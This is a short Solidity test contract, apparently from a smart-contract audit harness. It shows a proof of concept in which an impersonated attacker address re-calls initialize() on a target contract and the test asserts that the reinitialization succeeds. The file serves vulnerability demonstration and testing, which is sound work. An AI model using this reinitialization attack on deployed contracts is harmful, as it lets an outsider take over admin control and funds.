// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_583_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialization did not succeed");
    }
}
